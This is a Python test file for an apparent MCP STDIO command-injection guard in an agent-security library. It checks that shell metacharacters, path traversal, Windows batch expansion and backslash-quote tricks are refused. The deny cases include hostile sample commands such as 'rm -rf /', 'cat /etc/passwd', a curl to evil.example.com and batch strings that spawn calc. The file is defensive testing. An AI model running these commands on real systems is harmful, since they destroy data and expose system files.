"""Tests for the v0.7.6 MCP STDIO command-injection guard (ADD-2, carried from 2026-05-11).

Snyk ToxicSkills disclosed via Help Net Security 2026-05-05:
"1 in 4 MCP servers opens AI agent security to code execution risk".
MCP STDIO transport accepts an argv vector that often arrives via
the model's tool-call payload — a shell metachar in any element
opens an injection path. This guard fails-closed on shell metachars
and on path-traversal outside an operator-supplied CWD allowlist.

Primary source
--------------
https://www.helpnetsecurity.com/2026/05/05/ai-agent-security-skills-blind-spots/
"""

from __future__ import annotations

import pytest

from agent_airlock.mcp_spec.stdio_command_injection_guard import (
    StdioCommandInjectionDecision,
    StdioCommandInjectionGuard,
    StdioCommandInjectionVerdict,
)
from tests._hosts import on_host


class TestShellMetacharDeny:
    """Shell metacharacters in any argv element are denied."""

    @pytest.mark.parametrize(
        "payload",
        [
            "echo hi; rm -rf /",
            "ls && cat /etc/passwd",
            "true || curl evil.example.com",
            "cat foo | grep bar",
            "echo $(whoami)",
            "echo `whoami`",
            "echo a\nrm -rf /",
        ],
    )
    def test_metachar_in_argv_denied(self, payload: str) -> None:
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate({"command": "bash", "args": ["-c", payload]})
        assert isinstance(decision, StdioCommandInjectionDecision)
        assert decision.allowed is False
        assert decision.verdict == StdioCommandInjectionVerdict.DENY_SHELL_METACHAR

    def test_metachar_in_command_field_denied(self) -> None:
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate({"command": "bash; rm -rf /"})
        assert decision.allowed is False
        assert decision.verdict == StdioCommandInjectionVerdict.DENY_SHELL_METACHAR


class TestPathTraversalDeny:
    """Path traversal outside the operator-supplied cwd allowlist is denied."""

    def test_traversal_outside_allowlist_denied(self) -> None:
        guard = StdioCommandInjectionGuard(cwd_allowlist=("/srv/app",))
        decision = guard.evaluate({"command": "cat", "args": ["../../etc/passwd"]})
        assert decision.allowed is False
        assert decision.verdict == StdioCommandInjectionVerdict.DENY_PATH_TRAVERSAL

    def test_traversal_inside_allowlist_allowed(self) -> None:
        """A `../` that resolves inside the allowlist root is allowed."""
        guard = StdioCommandInjectionGuard(cwd_allowlist=("/srv/app",))
        decision = guard.evaluate({"command": "cat", "args": ["/srv/app/data/file.txt"]})
        assert decision.allowed is True

    def test_empty_allowlist_means_no_traversal_check(self) -> None:
        """Empty allowlist disables the traversal check (operators opt in)."""
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate({"command": "cat", "args": ["../../some/path"]})
        # No metachar, no allowlist → allow. The traversal check is opt-in.
        assert decision.allowed is True


class TestBenignCommandsAllowed:
    """Clean commands without metachars are not denied."""

    def test_simple_argv_allowed(self) -> None:
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate({"command": "python", "args": ["-m", "server"]})
        assert decision.allowed is True
        assert decision.verdict == StdioCommandInjectionVerdict.ALLOW

    def test_none_args_allowed(self) -> None:
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate(None)
        assert decision.allowed is True


class TestExtraMetacharsExtension:
    """Operators can extend the default metachar set."""

    def test_extra_metachar_caught(self) -> None:
        guard = StdioCommandInjectionGuard(extra_metachars=frozenset({"#"}))
        decision = guard.evaluate({"command": "echo hi #comment"})
        assert decision.allowed is False
        assert decision.verdict == StdioCommandInjectionVerdict.DENY_SHELL_METACHAR


class TestFactoryShape:
    """`policy_presets.mcp_stdio_command_injection_preset_defaults` factory."""

    def test_factory_returns_expected_config_shape(self) -> None:
        from agent_airlock.policy_presets import (
            mcp_stdio_command_injection_preset_defaults,
        )

        config = mcp_stdio_command_injection_preset_defaults()
        assert config["preset_id"] == "mcp_stdio_command_injection_2026_05_05"
        assert config["severity"] == "critical"
        assert config["default_action"] == "deny"
        assert on_host(config["advisory_url"], "helpnetsecurity.com")
        assert config["cwd_allowlist"] == ()
        assert config["extra_metachars"] == frozenset()

    def test_factory_overrides_propagate(self) -> None:
        from agent_airlock.policy_presets import (
            mcp_stdio_command_injection_preset_defaults,
        )

        config = mcp_stdio_command_injection_preset_defaults(
            cwd_allowlist=("/srv/app",),
            extra_metachars=frozenset({"#"}),
        )
        assert config["cwd_allowlist"] == ("/srv/app",)
        assert config["extra_metachars"] == frozenset({"#"})


class TestBadConstruction:
    """Construction-time validation rejects nonsense inputs."""

    def test_non_tuple_cwd_allowlist_rejected(self) -> None:
        with pytest.raises(TypeError, match="tuple"):
            StdioCommandInjectionGuard(cwd_allowlist=["/srv/app"])  # type: ignore[arg-type]

    def test_non_frozenset_extra_metachars_rejected(self) -> None:
        with pytest.raises(TypeError, match="frozenset"):
            StdioCommandInjectionGuard(extra_metachars={"#"})  # type: ignore[arg-type]


class TestBatchExpansion:
    """v0.10.40: a batch file's arguments go through cmd.exe, which expands ``%NAME%`` and
    ``!NAME!`` after the guard has read them, so a substring expansion can build a
    metacharacter the scan never saw. cross-spawn's CVE-2026-137199 is Windows batch-file
    injection; its advisory body was not read, and this is not claimed to match it."""

    @pytest.mark.parametrize(
        ("command", "arg"),
        [
            ("run.cmd", "%COMSPEC%"),
            ("run.cmd", "%PATH:~0,1%calc"),
            ("run.cmd", "%PATH:a=b%"),
            ("run.cmd", "!X!"),
            ("run.cmd", "x%=ExitCode%"),
            ("RUN.CMD", "%COMSPEC%"),
            ("run.bat", "%COMSPEC%"),
            ("C:\\tools\\run.bat", "%COMSPEC%"),
            ("run.cmd. ", "%COMSPEC%"),  # Windows drops trailing dots and spaces
            ("cmd", "%COMSPEC%"),
            ("cmd.exe", "%COMSPEC%"),
            ('"C:\\Program Files\\x\\run.cmd"', "%COMSPEC%"),
        ],
    )
    def test_an_expansion_in_a_batch_files_argument_is_refused(
        self, command: str, arg: str
    ) -> None:
        decision = StdioCommandInjectionGuard().evaluate({"command": command, "args": [arg]})
        assert not decision.allowed
        assert decision.verdict is StdioCommandInjectionVerdict.DENY_BATCH_EXPANSION
        assert "pass the value through env" in decision.detail
        assert decision.matched_metachar in ("%", "!")

    def test_a_list_command_is_read_by_its_program(self) -> None:
        guard = StdioCommandInjectionGuard()
        decision = guard.evaluate({"command": ["cmd", "/c", "run.bat", "%PATH:~0,1%calc"]})
        assert decision.verdict is StdioCommandInjectionVerdict.DENY_BATCH_EXPANSION
        decision = guard.evaluate({"command": ["node", "x.js", "%PATH%"]})
        assert decision.allowed

    @pytest.mark.parametrize("arg", ["100%", "50% off", "50% to 60%", "Hello! World!", "%%", "a"])
    def test_a_lone_percent_or_bang_is_text(self, arg: str) -> None:
        decision = StdioCommandInjectionGuard().evaluate({"command": "run.cmd", "args": [arg]})
        assert decision.allowed, arg

    @pytest.mark.parametrize("command", ["run.exe", "node", "python", "run.cmd.exe", "batch"])
    def test_a_command_that_is_not_a_batch_file_is_unchanged(self, command: str) -> None:
        for arg in ("%PATH%", "%PATH:~0,1%calc", "!X!"):
            decision = StdioCommandInjectionGuard().evaluate({"command": command, "args": [arg]})
            assert decision.allowed, (command, arg)

    def test_a_metachar_is_still_reported_as_one(self) -> None:
        decision = StdioCommandInjectionGuard().evaluate({"command": "run.cmd", "args": ["a&calc"]})
        assert decision.verdict is StdioCommandInjectionVerdict.DENY_SHELL_METACHAR


class TestBackslashQuoteFollowsTheHost:
    """``windows=None`` reads the host (0.19.0, GHSA-m6qr-m48x-3xhh); the rows are in
    ``tests/cves/test_cve_2026_137198_cross_spawn_backslash_quote.py``."""

    ARGS = {"command": "node", "args": ['a\\"', "--eval=x"]}

    def test_a_windows_host_refuses(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("sys.platform", "win32")
        decision = StdioCommandInjectionGuard().evaluate(self.ARGS)
        assert decision.verdict is StdioCommandInjectionVerdict.DENY_BACKSLASH_QUOTE

    def test_another_host_admits(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr("sys.platform", "linux")
        assert StdioCommandInjectionGuard().evaluate(self.ARGS).allowed

    def test_validate_stdio_command_reads_the_host_too(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from agent_airlock.mcp_spec.stdio_guard import (
            StdioGuardConfig,
            StdioInjectionError,
            validate_stdio_command,
        )

        config = StdioGuardConfig(allowed_binaries=frozenset({"node"}))
        monkeypatch.setattr("sys.platform", "win32")
        with pytest.raises(StdioInjectionError) as raised:
            validate_stdio_command(["node", 'a\\"'], config)
        assert raised.value.rule == "backslash_quote"
        monkeypatch.setattr("sys.platform", "darwin")
        validate_stdio_command(["node", 'a\\"'], config)

    def test_windows_must_be_a_bool(self) -> None:
        with pytest.raises(TypeError, match="windows must be a bool or None"):
            StdioCommandInjectionGuard(windows="yes")  # type: ignore[arg-type]

    def test_an_unset_windows_keeps_the_digest(self) -> None:
        from agent_airlock.guards import canonical_configuration

        assert "_windows" not in vars(StdioCommandInjectionGuard())
        assert canonical_configuration(StdioCommandInjectionGuard()) != canonical_configuration(
            StdioCommandInjectionGuard(windows=True)
        )
